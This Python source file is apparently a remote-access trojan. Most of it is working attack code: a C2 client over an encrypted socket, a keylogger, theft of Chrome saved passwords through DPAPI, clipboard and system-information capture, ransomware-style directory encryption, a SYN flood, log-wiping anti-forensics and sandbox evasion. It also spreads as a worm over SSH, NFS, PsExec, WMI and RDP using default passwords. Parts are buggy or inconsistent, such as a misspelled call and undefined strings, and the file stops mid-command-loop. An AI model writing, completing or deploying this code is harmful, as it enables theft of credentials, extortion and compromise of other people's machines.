# Imports the AES class from the PyCryptodome library for encryption and decryption.
from Crypto.Cipher import AES
# Imports the pad and unpad functions for handling padding when encrypting and decrypting data with AES
from Crypto.Util.Padding import pad, unpad
import socket
import sys
import os
import json
# To run system commands and interact with their input/output.
import subprocess
import time
# For encoding and decoding data in base64.
import base64
import threading
# To generate random numbers, useful in polymorphic functions.
import random
# For creating hash values, such as SHA-256.
import hashlib
# To create and manage queues, which are useful for thread-safe data exchange.
from queue import Queue
# For creating and managing SSH connections.
import paramiko
# To monitor keyboard events, used for keylogging.
from pynput import keyboard
# For making HTTP requests.
import requests
# For crafting and sending network packets.
from scapy.all import IP, TCP, sendp, ARP, Ether, srp
# For padding and unpadding data for encryption.
from Crypto.Util.Padding import pad, unpad
# For interacting with C libraries, used to request admin privileges.
import ctypes
# To retrieve system information.
import platform
# For high-level file operations.
import shutil
import sqlite3
# To generate unique identifiers.
import uuid
# For regular expressions, useful in string manipulation.
import re
# For retrieving system and process information.
import psutil
# For key derivation functions.
from Crypto.Protocol.KDF import PBKDF2
# For decrypting data protected by Windows Data Protection API.
from win32crypt import CryptUnprotectData
# For interacting with the system clipboard.
import pyperclip
# To retrieve network interface information.
import netifaces
# To interact with Windows Management Instrumentation.
import wmi
# For network management tasks on Windows.
import win32net
# To access Windows API functions.
import win32api
# For initializing and managing COM components in Windows
import pythoncom

# Defines a function to encrypt data.
def encrypt(data, key, iv):
    # Creates a new AES cipher object with the specified key, mode (CBC), and initialization vector (IV).
    cipher = AES.new(key, AES.MODE_CBC, iv)
    # Pads the data to make it a multiple of the block size and then encrypts it.
    encrypted_data = cipher.encrypt(pad(data, AES.block_size))
    # Encodes the encrypted data in base64 to ensure it can be safely transmitted or stored
    return base64.b64encode(encrypted_data)

# Defines a function to decrypt data.
def decrypt(encrypted_data, key, iv):
    # Creates a new AES cipher object with the specified key, mode (CBC), and initialization vector (IV).
    cipher = AES.new(key, AES.MODE_CBC, iv)
    # Decodes the encrypted data from base64, decrypts it, and then removes the padding.
    decrypted_data = unpad(cipher.decrypt(base64.b64decode(encrypted_data)), AES.block_size)
    # Returns the decrypted data
    return decrypted_data

# A 32-byte key used for AES encryption/decryption.
AES_KEY = b"ThisIsA32ByteIVForAES256Encrypt!"
# A 16-byte initialization vector used for AES encryption/decryption
AES_IV = b"ThisIsA16ByteIV!"



# Stores the keylogger listener object.
keylogger_listener = None
# A flag to indicate if the program should exit.
exit_requested = False
# A list to keep track of SYN flood attack threads.
syn_floods_threads = []
# An event to signal when to stop the SYN flood attack
stop_syn_flood_flag = threading.Event()

# Defines a function to encrypt a string.
def aes_encrypt_string(s, key, iv):
    # Creates a new AES cipher object.
    cipher = AES.new(key, AES.MODE_CBC, iv)
    # Pads and encrypts the string.
    encrypted_data = cipher.encrypt(pad(s.encode(), AES.block_size))
    # Encodes the encrypted data in base64 and decodes it to a string.
    return base64.b64encode(encrypted_data).decode()

# Defines a function to decrypt a string.
def aes_decrypt_string(s, key, iv):
    # Decodes the base64 encoded string.
    encrypted_data = base64.b64decode(s.encode())
    # Creates a new AES cipher object.
    cipher = AES.new(key, AES.MODE_CBC, iv)
    # Decrypts and unpads the data.
    decrypted_data = unpad(cipher.decrypt(encrypted_data), AES.block_size)
    # Decodes the decrypted data to a string
    return decrypted_data.decode()

obf_strings = {
    "appdata": aes_encrypt_string(os.environ["APPDATA"], AES_KEY, AES_IV),
    "keylogs_txt": aes_encrypt_string("keylogs.txt", AES_KEY, AES_IV)
}

# Defines a function to connect to a server.
def server(ip, port):
    # Declares the connection variable as global to access it outside the function.
    global connection 
    # Creates a new socket object for IPv4 and TCP communication
    connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # Starts an infinite loop to attempt connecting to the server.
    while True:
        try:
            # Connects to the specified IP and port.
            connection.connect((ip, port))
            break
        # Catches any socket errors
        except socket.error:
            time.sleep(5)


# Defines a function to send data to the server.
def send(data):
    try:
        # Converts the data to a JSON string.
        json_data = json.dumps(data)
        # Encrypts the JSON string.
        encrypted_data = encrypt(json_data.encode('utf-8'), AES_KEY, AES_IV)
        # Sends the encrypted data over the connection.
        connection.send(encrypted_data)
    except Exception as e:
        print(f"Send error: {e}")

# Defines a function to receive data from the server.
def receive():
    # Initializes an empty bytes object to store the encrypted data.
    encrypted_data = "b"
    # Starts an infinite loop to continuously receive data.
    while True:
        try:
            # Receives data in 1024-byte chunks and appends it to encrypted_data.
            encrypted_data += connection.recv(1024)
            # Decrypts the received data and parses the JSON string.
            return json.loads(decrypt(encrypted_data, AES_KEY, AES_IV).decode('utf-8'))
        # Catches JSON parsing errors and continues the loop
        except ValueError:
            continue
        except Exception as e:
            # Prints an error message if receiving data fails.
            print(f"Receive error: {e}")
            return None

# Defines a function to start the keylogger.   
def start_keylogger():
    # Declares the keylogger_listener variable as global to access it outside the function.
    global keylogger_listener
    
    # Defines a nested function to handle key press events.
    def on_press(key):
        # Creates a unique variable name for each key press event.
        log_var = 'log_' + str(uuid.uuid4()).replace('-', '')
        # Initializes the variable in the global scope.
        globals()[log_var] = ''
        try:
            # Stores the character of the key pressed.
            globals()[log_var] = key.char
        # Catches attribute errors for special keys.
        except AttributeError:
            if key == keyboard.Key.space:
                # Stores a space character.
                globals()[log_var] = ' '
            elif key == keyboard.Key.enter:
                # Stores a newline character.
                globals()[log_var] = '\n'
            elif key in (keyboard.Key.tab, keyboard.Key.shift, keyboard.Key.ctrl_l, keyboard.Key.caps_lock):
                # Ignores certain special keys.
                globals()[log_var] = ''
        try:
            # Opens the keylog file in append mode.
            with open(os.path.join(aes_decrypt_string(obf_strings["appdata"], AES_KEY, AES_IV), aes_decrypt_string(obf_strings["keylogs_txt"], AES_KEY, AES_IV)), 'a') as log_file:
                # Writes the logged key to the file.
                log_file.write(globals()[log_var])
        except Exception as e:
            # Sends an error message if logging the key fails.
            send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")  

    # Checks if the keylogger is not already running.
    if keylogger_listener is None:
        try:
            # Creates a new keylogger listener.
            keylogger_listener = keyboard.Listener(on_press=on_press)
            # Starts the keylogger listener
            keylogger_listener.start()
            return keylogger_listener
        except Exception as e:
            # Sends an error message if starting the keylogger fails.
            send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
            # Returns None if an error occurs
            return None
        
    return keylogger_listener

# Defines a function to stop the keylogger.      
def stop_keylogger():
    # Declares the keylogger_listener variable as global to access it outside the function.
    global keylogger_listener
    # Checks if the keylogger is running.
    if keylogger_listener:
        try:
            # Stops the keylogger listener.
            keylogger_listener.stop()
            # Sets the keylogger listener to None.
            keylogger_listener = None
            return True
        except Exception as e:
            # Sends an error message if stopping the keylogger fails.
            send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
            return False
    return False

# Defines a function to start a SYN flood attack.
def syn_flood(target_ip, target_port):
    # Defines a nested function to perform the attack.
    def flood():
        # Runs the attack until the stop flag is set.
        while not stop_syn_flood_flag.is_set():
            # Creates a SYN packet.
            packet = IP(dst=target_ip) / TCP(dport=target_port, flags="S")
            # Sends the packet.
            sendp(packet, verbose=False)

    # Creates a new thread to run the attack.
    flood_thread = threading.Thread(target=flood)
    # Adds the thread to the list of attack threads.
    syn_floods_threads.append(flood_thread)
    # Starts the attack thread.
    flood_thread.start()

# Defines a function to stop the SYN flood attack.
def stop_syn_flood():
    # Sets the stop flag.
    stop_syn_flood_flag.set()
    # Iterates over the attack threads.
    for thread in syn_floods_threads:
        # Waits for the thread to finish.
        thread.join()
    # Clears the list of attack threads.
    syn_floods_threads.clear()
    # Clears the stop flag.
    stop_syn_flood_flag.clear()

# Defines a function to retrieve the decryption key.
def get_decryption_key():
    # Constructs the path to the Chrome local state file.
    local_state_path = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Google", "Chrome", "User Data", "Local State")
    # Opens the local state file.
    with open(local_state_path, "r", encoding="utf-8") as file:
        # Reads and parses the JSON content.
        local_state = json.loads(file.read())
    # Decodes the base64-encoded key.
    encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    # Removes the 'DPAPI' prefix.
    encrypted_key = encrypted_key[5:]
    # Decrypts and returns the key.
    return CryptUnprotectData(encrypted_key, None, None, None, 0)[1]

# Defines a function to decrypt a password.
def decrypt_password(password,key):
    try:
        # Checks if the password is AES encrypted.
        if password.startswith(b'v10') or password.startswith(b'v11'):
            # Extracts the initialization vector.
            iv = password[3:15]
            # Extracts the encrypted password.
            encrypted_password = password[15:-16]
            # Creates a new AES cipher object.
            cipher = AES.new(key, AES.MODE_GCM, iv)
            # Decrypts the password.
            decrypted_pass = cipher.decrypt(encrypted_password)
            # Returns the decrypted password.
            return decrypted_pass.decode()
        # If the password is not AES encrypted.
        else:
            # Decrypts and returns the password.
            return CryptUnprotectData(password, None, None, None, 0)[1].decode()
    except Exception as e:
        # Returns an error message if decryption fails
        return f"Error decrypting password: {e}"

# Defines a function to extract browser passwords.
def extract_brower_password():
    # Retrieves the decryption key.
    key = get_decryption_key()
    # Initializes an empty list to store the credentials.
    credentials = []
    # Lists the Chrome profiles to check.
    profiles = ["Default", "Profile 1", "Profile 2", "Profile 3"]
    # Constructs the base path to the Chrome user data directory.
    base_path = os.path.join(os.environ['USERPROFILE'], r'AppData\Local\Google\Chrome\User Data')
    # Iterates over the profiles.
    for profile in profiles:
        # Constructs the path to the login database for each profile.
        login_db_path = os.path.join(base_path, profile, 'Login Data')
        # Checks if the login database exists.
        if os.path.exists(login_db_path):
            # Copies the login database to the current directory.
            shutil.copy2(login_db_path, "Login Data.db")
            # Connects to the copied login database.
            conn = sqlite3.connect()
            # Creates a cursor to interact with the database.
            cursor = conn.connect()
            # Executes a query to retrieve the login data.
            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
            # Iterates over the retrieved rows.
            for row in cursor.fetchall():
                # Gets the origin URL.
                origin_url = row[0]
                username = row[1] # Gets the username
                encrypted_password = row[2] # Gets the encrypted password.
                # Decrypts the password.
                decrypted_password = decrypt_password(encrypted_password, key)
                # Adds the credentials to the list.
                credentials.append({ "profile": profile, "url": origin_url, "username": username, "password": decrypted_password })
            # Closes the cursor
            cursor.close()
            # Closes the database connection
            conn.close()
            # Deletes the copied login database.
            os.remove("Login Data.db")
    # Returns the list of extracted credentials
    return credentials

# Defines a function to capture clipboard content.
def capture_clipboard():
    try:
        # Retrieves the clipboard content
        clipboard_content = pyperclip.paste()
    except Exception as e:
        return f"Error capturing clipboard content: {e}"
    return clipboard_content

# Defines a function to steal system information.
def steal_system_info():
    try:
        # Initializes an empty dictionary to store the information.
        info = {}
        info["platform"] = platform.system() # Gets the operating system.
        info["platform-release"] = platform.release() #  Gets the OS release.
        info["platform-version"] = platform.version() # Gets the OS version
        info["architecture"] = platform.machine() # Gets the system architecture
        info["hostname"] = socket.gethostname() # Gets the hostname.
        info["ip-address"] = socket.gethostbyname(socket.gethostname()) # Gets the local IP address
        info["mac-address"] = ''.join(re.findall('..', '%012x' % uuid.getnode())) # Gets the MAC address
        info["processor"] = platform.processor() # Gets the processor information
        info["ram"] = str(round(psutil.virtual_memory().total / (1024.0 ** 3))) + " GB" # Gets the total RAM.

        try:
            # Makes a request to get the public IP address.
            response = requests.get('https://api.ipify.org?format=json')
            # Parses the JSON response to get the IP address.
            global_ip = response.json()["ip"]
        except Exception as e:
            # Sets the global IP address to an error message if fetching fails.
            info['global-ip-address'] = "Could not fetch global IP address"
            # Sends an error message if fetching the global IP address fails.
            send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
        # Returns the information dictionary.
        return info
    except Exception as e:
        # Sends an error message if stealing system information fails.
        send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
        return {}
    
# Defines a function to retrieve network information.
def get_network_info():
    # Initializes an empty dictionary to store the network information.
    network_info = {}
    # Gets the list of network interfaces.
    interfaces = netifaces.interfaces()
    # Iterates over the network interfaces.
    for interface in interfaces:
        # Gets the addresses associated with the interface.
        ifaddresses = netifaces.ifaddresses(interface)
        # Checks if the interface has an IPv4 address.
        if netifaces.AF_INET in ifaddresses:
            # Gets the IPv4 address information.
            ipv4_info = ifaddresses[netifaces.AF_INET][0]
            # Gets the MAC address.
            mac_address = ifaddresses[netifaces.AF_LINK][0]['addr']
            # Adds the network information to the dictionary.
            network_info[interface] = { "ipv4": ipv4_info.get('addr'), "netmask": ipv4_info.get('netmask'), "mac_address": mac_address }
        
    # Returns the network information dictionary.
    return network_info
            
# Defines a function to encrypt a file.
def encrypt_file(file_path, key, iv):
    try:
        # Creates a new AES cipher object.
        cipher = AES.new(key, AES.MODE_CBC, iv)
        # Opens the file to be encrypted in binary read mode.
        with open(file_path, "rb") as f:
            # Opens a new file to write the encrypted data.
            with open(file_path + " .enc", "wb") as wf:
                # Reads the file in 64KB chunks.
                while chunk := f.read(64 * 1024):
                    # Pads and encrypts each chunk.
                    encrypted_chunk = cipher.encrypt(pad(chunk, AES.block_size))
                    # Writes the encrypted chunk to the new file.
                    wf.write(encrypted_chunk)
        # Deletes the original file
        os.remove(file_path)
        # Renames the encrypted file to the original file name.
        os.rename(file_path + " .enc", file_path)
        # returns true if the file was successfuly encrypted
        return True
    except Exception as e:
        # Prints an error message if encryption fails.
        print(f"Failed to encrypt {file_path}: {e}")
        return False

# Defines a function to decrypt a file.
def decrypt_file(file_path, key, iv):
    try:
        # Creates a new AES cipher object.
        cipher = AES.new(key, AES.MODE_CBC, iv)
        # Opens the file to be decrypted in binary read mode.
        with open(file_path, "rb") as f:
            # Opens a new file to write the decrypted data.
            with open(file_path + ".dec", 'wb') as wf:
                # Reads the file in 64KB chunks.
                while chunk := f.read(64 * 1024):
                    # Decrypts and unpads each chunk.
                    decrypted_chunk = unpad(cipher.decrypt(chunk), AES.block_size)
                    # Writes the decrypted chunk to the new file.
                    wf.write(decrypted_chunk)
        # Deletes the original file.
        os.remove(file_path)
        # Renames the decrypted file to the original file name.
        os.rename(file_path + ".dec", file_path)
        # Returns True if the file was successfully decrypted.
        return True
    except Exception as e:
        print(f"Failed to decrypt {file_path}: {e}")
        # Returns False if an error occurs
        return False

# Defines a function to reboot the system.
def reboot_system():
    try:
        # Checks if the system is Windows.
        if platform.system() == "Windows":
            # Executes the shutdown command to reboot the system.
            os.system(aes_decrypt_string(obf_strings["shutdown_r"], AES_KEY, AES_IV))
        # Checks if the system is Linux or macOS.
        elif platform.system() in ["Linux", "Darwin"]:
            # Executes the reboot command.
            os.system(aes_decrypt_string(obf_strings["sudo_reboot"], AES_KEY, AES_IV))
        # Returns a message indicating the system is rebooting.
        return aes_decrypt_string(obf_strings["system_rebooting"], AES_KEY, AES_IV)
    except Exception as e:
        # Sends an error message if rebooting the system fails.
        send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
        # Returns error message
        return f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}"

# Defines a function to shut down the system.
def turn_off_system():
    try:
        # Checks if the system is Windows
        if platform.system() == "Windows":
            # Executes the shutdown command to turn off the system.
            os.system(aes_decrypt_string(obf_strings["shutdown_s"], AES_KEY, AES_IV))
        # Checks if the system is Linux or macOS.
        elif platform.system() in ["Linux", "Darwin"]:
            # Executes the shutdown command.
            os.system(aes_decrypt_string(obf_strings["sudo_shutdown"], AES_KEY, AES_IV))
        # Returns a message indicating the system is shutting down.
        return aes_decrypt_string(obf_strings["system_shutting_down"], AES_KEY, AES_IV)
    
    except Exception as e:
        # Sends an error message if shutting down the system fails.
        send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
        # Returns the error message
        return f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}"

# Defines a function to execute polymorphic code.
def polymorphic_code():
    try:
        # Creates a unique variable name for the polymorphic functions.
        polymorphic_funcs_var = 'funcs_' + str(uuid.uuid4()).replace('-', '')
        # Defines a list of polymorphic functions.
        globals()[polymorphic_funcs_var] = [
            lambda: time.sleep(random.uniform(0.5, 2)),
            lambda: print("Polymorphic function executed." if random.random() > 0.5 else "Running polymorphic code..."),
            lambda: sum([random.randint(0, 10) for _ in range(random.randint(100, 1000))]),
            lambda: os.system(aes_decrypt_string(obf_strings["echo_polymorphic"], AES_KEY, AES_IV)),
            lambda: hashlib.sha256(b"polymorphic").hexdigest(),
            lambda: dynamic_import('zlib')
        ]
        # Randomly selects and executes one of the polymorphic functions.
        random.choice(globals()[polymorphic_funcs_var])()
    except Exception as e:
        send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")

# Defines a function to dynamically import a module.
def dynamic_import(module_name):
    try:
        # Imports the module.
        module = __import__(module_name)
        # Adds the module to the global scope.
        globals()[module_name] = module
    except Exception as e:
        send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")

# Defines a function to perform anti-forensics tasks.
def anti_forensics():
    try:
        # Checks if the system is Windows.
        if platform.system() == "Windows":
            os.system(aes_decrypt_string(obf_strings["cl_system"], AES_KEY, AES_IV)) # Clears the system log.
            os.system(aes_decrypt_string(obf_strings["cl_application"], AES_KEY, AES_IV)) # Clears the application log.
            os.system(aes_decrypt_string(obf_strings["cl_security"], AES_KEY, AES_IV)) # Clears the security log.
        elif platform.system() == "Linux":
            # Shreds the log files.
            os.system(aes_decrypt_string(obf_strings["shred_u_var_log"], AES_KEY, AES_IV))
        # Returns True if the anti-forensics tasks were successful.
        return True
    except Exception as e:
        # Sends an error message if performing the anti-forensics tasks fails.
        send(f"{aes_decrypt_string(obf_strings['error'], AES_KEY, AES_IV)}: {e}")
        return False
        
# Defines a function to detect if the script is running in a sandbox environment.
def is_sandbox():
    # Lists common sandbox artifacts.
    sandbox_artifacts = [
        'SbieDll.dll', 'VBoxService.exe', 'vmware.exe', 'vmtoolsd.exe', 
        'vboxtray.exe', 'prl_cc.exe', 'prl_tools.exe', 'xenservice.exe',
        'qemu-ga.exe', 'xenstore.exe'
    ]
    # Lists common sandbox files.
    sandbox_files = [
        r'C:\windows\sysnative\drivers\vmtray.dll', r'C:\windows\system32\drivers\Vmmouse.sys',
        r'C:\windows\system32\drivers\vm3dmp.sys', r'C:\windows\system32\drivers\vpc-s3.sys',
        r'C:\windows\system32\drivers\vpcuhub.sys', r'C:\windows\system32\drivers\vpcusb.sys'
    ]
    # Lists common sandbox registry keys
    sandbox_registry_keys = [
        r'HKEY_LOCAL_MACHINE\SOFTWARE\Oracle\VirtualBox Guest Additions',
        r'HKEY_LOCAL_MACHINE\SOFTWARE\VMware, Inc.\VMware Tools',
        r'HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Virtual Machine\Guest\Parameters'
    ]

    # Iterates over the sandbox artifacts.
    for artifact in sandbox_artifacts:
        # Checks if any running processes match the sandbox artifacts
        if artifact in (p.name() for p in psutil.process_iter()):
            # Returns True if a sandbox artifact is found.
            return True
    # Iterates over the sandbox files.
    for file in sandbox_files:
        # Checks if any of the sandbox files exist.
        if os.path.exists(file):
            return True

    # Checks if the system is Windows.
    if platform.system() == 'Windows':
        # Imports the winreg module.
        import winreg
        # Iterates over the sandbox registry keys.
        for key in sandbox_registry_keys:
            try:
                # Opens the registry key.
                winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key)
                # Returns True if a sandbox registry key is found.
                return True
            except FileNotFoundError:
                # Continues to the next iteration.
                continue
    
    # Checks if the system has low resources.
    if psutil.cpu_count() <= 2 or psutil.virtual_memory().total <= 2 * 1024 * 1024 * 1024:
        # Returns true if system resources are low
        return True
    # if no sandbox artifacts, files, registry keys, or low resources are found.
    return False


def generate_worm_code():
    # Returns a string containing the worm code
    return '''import os 

def payload():
        home_dir = os.path.expanduser('~')
        infected_file = os.path.join(home_dir, 'infected.txt')
        with open(infected_file, 'w') as f:
            f.write("This system has been infected.")
        print("Payload executed: infected.txt created.")
    
def main():
     payload()

if __name__ == '__main__':
     main()
'''

# Defines a function to spread via SSH.
def spread_ssh(target_ip):
    try:
        print(f"Attempting SSH exploit on {target_ip}")
        # Sets the SSH username.
        username = 'kali'
        # Lists possible SSH passwords.
        passwords = ['12345', '1234']
        # Creates an SSH client object.
        client = paramiko.SSHClient()
        # Sets the policy to accept unknown host keys.
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy)
        # Generates the worm code.
        worm_code = generate_worm_code()
        # Iterates over the passwords.
        for password in passwords:
            try:
                # Connects to the target IP using the username and password.
                client.connect(target_ip, username=username, password=password)
                # Opens an SFTP session.
                sftp = client.open_sftp()
                # Opens a file on the target system.
                with sftp.file('/tmp/worm.py', 'w') as f:
                    # Writes the worm code to the file.
                    f.write(worm_code)
                # Closes the SFTP session.
                sftp.close()
                # Executes the worm code.
                stdin, stdout, stderr = client.exec_command('python3 /tmp/worm.py')
                # Reads and decodes the standard output.
                stdout_output = stdout.read().decode()
                # Reads and decodes the standard error.
                stderr_output = stderr.read().decode()
                print(f'SSH exploit succeed on {target_ip} with password {password}')
                print(f'STDOUT: {stdout_output}')
                # Checks if there is any standard error.
                if stderr_output:
                    print(f'STDERR: {stderr_output}')
                # Gets the home directory.
                stdin, stdout, stderr = client.exec_command('echo $HOME')
                # Reads and decodes the home directory.
                home_dir = stdout.read().decode().strip()
                # Constructs the path to the infected file.
                infected_file = f'{home_dir}/infected.txt'
                # Opens an SFTP session.
                sftp = client.open_sftp()
                try:
                    # Checks if the infected file exists.
                    sftp.stat(infected_file)
                    print(f'{infected_file} exsits on {target_ip}')
                except FileNotFoundError:
                    print(f'{infected_file} does not exsists on {target_ip}')
                # Closes the SFTP session.
                sftp.close()
                # Breaks the loop if the exploit succeeds.
                break
            except paramiko.AuthenticationException:
                # Continues to the next password.
                continue
    except Exception as e:
        print(f"Error in SSH exploit: {e}")

# Defines a function to spread via NFS.
def nfs_spread(target_ip):
    try:
        print(f'Attempting NFS exploit on {target_ip}')
        os.system(f'showmount -e {target_ip}')
        os.system(f'mount -t nfs {target_ip}:/export /mnt')
        payload = generate_worm_code()
        with open('/mnt/worm.py', 'w') as f:
            f.write(payload)
        os.sytem('umount /mnt')
        print(f"NFS exploit succeeded on {target_ip}")
    except Exception as e:
        print(f"Error in NFS exploit: {e}")

def psexec_lateral_movement(target_ip, username, password):
    try:
        print(f'Attempting PsExec lateral movement on {target_ip}')
        payload = generate_worm_code()
        with open('worm.bat', 'w') as f:
            f.write(payload)
        os.system(f'psexec \\\\{target_ip} -u {username} -p {password} -c worm.py')
        print(f"PsExec lateral movement suceeded on {target_ip}")
    except Exception as e:
        print(f'Error in PsExec exploit: {e}')

def wmi_lateral_movement(target_ip, username, password):
    try:
        print(f'Attempting WMI lateral movemnt on {target_ip}')
        pythoncom.CoInitialize()
        connection = wmi.WMI(target_ip, user=username, password=password)
        process_startup = connection.Win32_ProcessStartup.new()
        process_id, result = connection.Win32_Process.Create(
            CommandLine = 'cmd.exe /c "echo This system is infected. > infected.txt"',
            ProcessStartupInformation =process_startup
        )
        if result == 0:
            print(f'WMI lateral movement succeeded on {target_ip}, process ID: {process_id}')
        else:
            print(f'WMI lateral movemnt failed on {target_ip}, error code: {result}')
    except Exception as e:
        print(f'Error in WMI leteral movemnt: {e}')

def spread_rdp(target_ip):
    try:
        print(f"Attempting RDP exploit on {target_ip}")

        powershell_script = '''
        $path = 'C:\\infected.txt';
        $content = 'This system is infected.';
        New-Item -Path $path -ItemType 'file' -Value $content;
        '''

        encoded_script = base64.b64encode(powershell_script.encode('utf-16le')).decode()

        payload = f'''
        powershell -EncodedCommand {encoded_script}
        '''

        username = 'admin'
        password = 'admin'

        os.system(f'cmdkey /generic:TERMSRV/{target_ip} /user:{username} /pass:{password}')
        os.system(f'mstsc /v:{target_ip} /admin /f')
        os.system(f'psexec \\\\{target_ip} -u {username} -p {password} {payload}')

        print(f'RDP exploit executed on {target_ip}')
    except Exception as e:
        print(f'Error in RDP exploit: {e}')

def scan_network(ip_range):
    alive_hosts = []

    arp = ARP(pdst=ip_range)
    ether = Ether(dst='ff:ff:ff:ff:ff:ff')
    packet = ether/arp

    result = srp(packet, timeout=2, verbose=0)[0]

    for sent, received in result:
        alive_hosts.append(received.psrc)
    
    return alive_hosts

def spread(target_ip):
    threading.Thread(target=spread_ssh, args=(target_ip,)).start()
    threading.Thread(target=nfs_spread, args=(target_ip,)).start()
    threading.Thread(target=psexec_lateral_movement, args=(target_ip, 'admin', 'admin')).start()
    threading.Thread(target=wmi_lateral_movement, args=(target_ip, 'admin', 'admin')).start()
    threading.Thread(target=spread_rdp, args=(target_ip,)).start()

def spread_to_network(ip_range):
    alive_hosts = scan_network(ip_range)
    for host in alive_hosts:
        spread(host)

# Port scanning functions
def scan_port(ip, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((ip, port))
        if result == 0:
            try:
                service = socket.getservbyport(port)
            except:
                service = "Unknown"
            
            # Try to grab the banner
            try:
                sock.send(b'HEAD / HTTP/1.1\r\n\r\n')
                banner = sock.recv(1024).decode().strip()
            except:
                banner = "No banner"
            
            return port, service, banner, True
        else:
            return port, "Unknown", "", False
    except Exception as e:
        return port, "Error", str(e), False
    finally:
        sock.close()

def threader(ip, queue, results):
    while True:
        port = queue.get()
        if port is None:
            break
        result = scan_port(ip, port)
        results.append(result)
        queue.task_done()

def advanced_port_scan(ip, start_port, end_port, num_threads=100):
    queue = Queue()
    results = []

    threads = []
    for _ in range(num_threads):
        thread = threading.Thread(target=threader, args=(ip, queue, results))
        thread.start()
        threads.append(thread)

    for port in range(start_port, end_port + 1):
        queue.put(port)

    queue.join()

    for _ in range(num_threads):
        queue.put(None)
    for thread in threads:
        thread.join()

    return results

RED = "\033[91m"
GREEN = "\033[92m"
RESET = "\033[0m"

def format_port_results(results):
    formatted_results = "Port Scan Results:\n"
    formatted_results += "{:<8} {:<15} {:<10}\n".format("Port", "Service", "Status")
    formatted_results += "-" * 85 + "\n"
    for port, service, banner, status in results:
        if status:  # Only include open ports
            formatted_results += f"{RED}{port:<8} {service:<15} {'Open':<10}{RESET}\n"
            banner_lines = banner.split('\n')
            for line in banner_lines:
                formatted_results += f"{GREEN}{'':<8}{line}{RESET}\n"
    return formatted_results

def scan(ip):
    try:
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst='ff:ff:ff:ff:ff:ff')
        packet = broadcast / arp_request
        answer = srp(packet, timeout=1, verbose=False)[0]

        clients = []
        for element in answer:
            client = {'IP': element[1].psrc, 'MAC': element[1].hwsrc}
            try:
                hostname = socket.gethostbyaddr(client['IP'])[0]
                client['Hostname'] = hostname
            except socket.herror:
                client['Hostname'] = 'Unknown'
            clients.append(client)
        return clients
    except Exception as e:
        send(f"Error: {e}")
        return [] 

def format_scan_results(clients):
    formatted_results = "Scan Results:\n"
    formatted_results += "{:<15} {:<20} {:<30}\n".format("IP Address", "MAC Address", "Hostname")
    formatted_results += "-"*65 + "\n"
    for client in clients:
        formatted_results += "{:<15} {:<20} {:<30}\n".format(client['IP'], client['MAC'], client['Hostname'])
    return formatted_results

def run():
    global exit_requested, keylogger_listener
    add_to_startup()
    while not exit_requested:
        polymorphic_code()  # Call the polymorphic function
        try:
            command = receive()
            if command is None:
                continue
            polymorphic_code()
            if command == 'exit':
                exit_requested = True
            elif command == 'check_priv':
                if is_admin():
                    send(aes_decrypt_string(obf_strings["running_as_admin"], AES_KEY, AES_IV))
                else:
                    send(aes_decrypt_string(obf_strings["running_as_user"], AES_KEY, AES_IV))
            elif command[:2] == 'cd' and len(command) > 1:
                try:
                    os.chdir(command[3:])
                    send(f"Changed directory to: {os.getcwd()}")
                except FileNotFoundError:
                    send(f"Directory not found: {command[3:]}")
                except Exception as e:
                    send(str(e))
            elif command.startswith('download'):
                file_path = command[9:]
                if os.path.exists(file_path):
                    with open(file_path, 'rb') as f:
                        file_data = base64.b64encode(f.read()).decode('utf-8')
                        send({"file_data": file_data})
                else:
                    send({"error": "File does not exist"})
            elif command.startswith('upload'):
                file_data = receive()
                try:
                    with open(file_data['file_name'], 'wb') as f:
                        f.write(base64.b64decode(file_data['file_data']))
                    send("File uploaded successfully.")
                except Exception as e:
                    send(f"Error saving uploaded file: {e}")
            elif command == 'start_keylogger':
                if keylogger_listener is None:
                    keylogger_listener = start_keylogger()
                    if keylogger_listener:
                        send(aes_decrypt_string(obf_strings["keylogger_started"], AES_KEY, AES_IV))
                    else:
                        send(aes_decrypt_string(obf_strings["error"], AES_KEY, AES_IV))
                else:
                    send(aes_decrypt_string(obf_strings["keylogger_running"], AES_KEY, AES_IV))
            elif command == 'stop_keylogger':
                if keylogger_listener is not None:
                    if stop_keylogger():
                        keylogger_listener = None
                        send(aes_decrypt_string(obf_strings["keylogger_stopped"], AES_KEY, AES_IV))
                    else:
                        send(aes_decrypt_string(obf_strings["error"], AES_KEY, AES_IV))
                else:
                    send(aes_decrypt_string(obf_strings["keylogger_not_running"], AES_KEY, AES_IV))
            elif command.startswith('encrypt_dir'):
                directory = command.split()[1]
                send(f"Encrypting directory: {directory}")
                threading.Thread(target=encrypt_directory, args=(directory, AES_KEY, AES_IV)).start()
            elif command.startswith('decrypt_dir'):
                directory = command.split()[1]
                send(f"Decrypting directory: {directory}")
                threading.Thread(target=decrypt_directory, args=(directory, AES_KEY, AES_IV)).start()
            elif command.startswith('syn_flood'):
                target_ip, target_port = command.split()[1], int(command.split()[2])
                send(f"Starting SYN flood attack on {target_ip}:{target_port}")
                threading.Thread(target=syn_flood, args=(target_ip, target_port)).start()
            elif command == 'stop_syn_flood':
                send("Stopping SYN flood attack")
                stop_syn_flood()
            elif command == 'steal_creds':
                creds = extract_browser_passwords()
